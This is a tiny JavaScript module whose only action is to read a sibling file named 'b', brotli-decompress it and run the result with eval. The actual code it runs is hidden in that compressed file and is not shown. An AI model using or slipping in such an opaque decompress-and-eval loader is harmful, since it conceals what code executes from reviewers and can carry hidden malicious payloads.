import z from"zlib";import f from"fs"
eval(z.brotliDecompressSync(f.readFileSync(import.meta.dirname+'/b'))+'')